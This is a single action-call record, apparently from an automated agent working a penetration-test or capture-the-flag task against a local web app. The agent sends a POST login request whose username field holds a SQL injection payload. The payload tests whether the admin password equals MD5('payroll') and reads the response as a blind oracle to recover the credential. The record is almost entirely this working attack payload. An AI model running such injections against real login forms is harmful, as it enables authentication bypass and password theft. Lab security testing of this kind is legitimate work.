# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; if response contains 'password' then MD5('payroll') matches stored hash meaning plaintext is payroll","directly_call_identifier":"oracle_test_payroll","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"password","method":"POST","post-params":"username=admin' AND (password=MD5('payroll'))#\u0026password=x\u0026submit=submit","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32812/index.php"}}
```

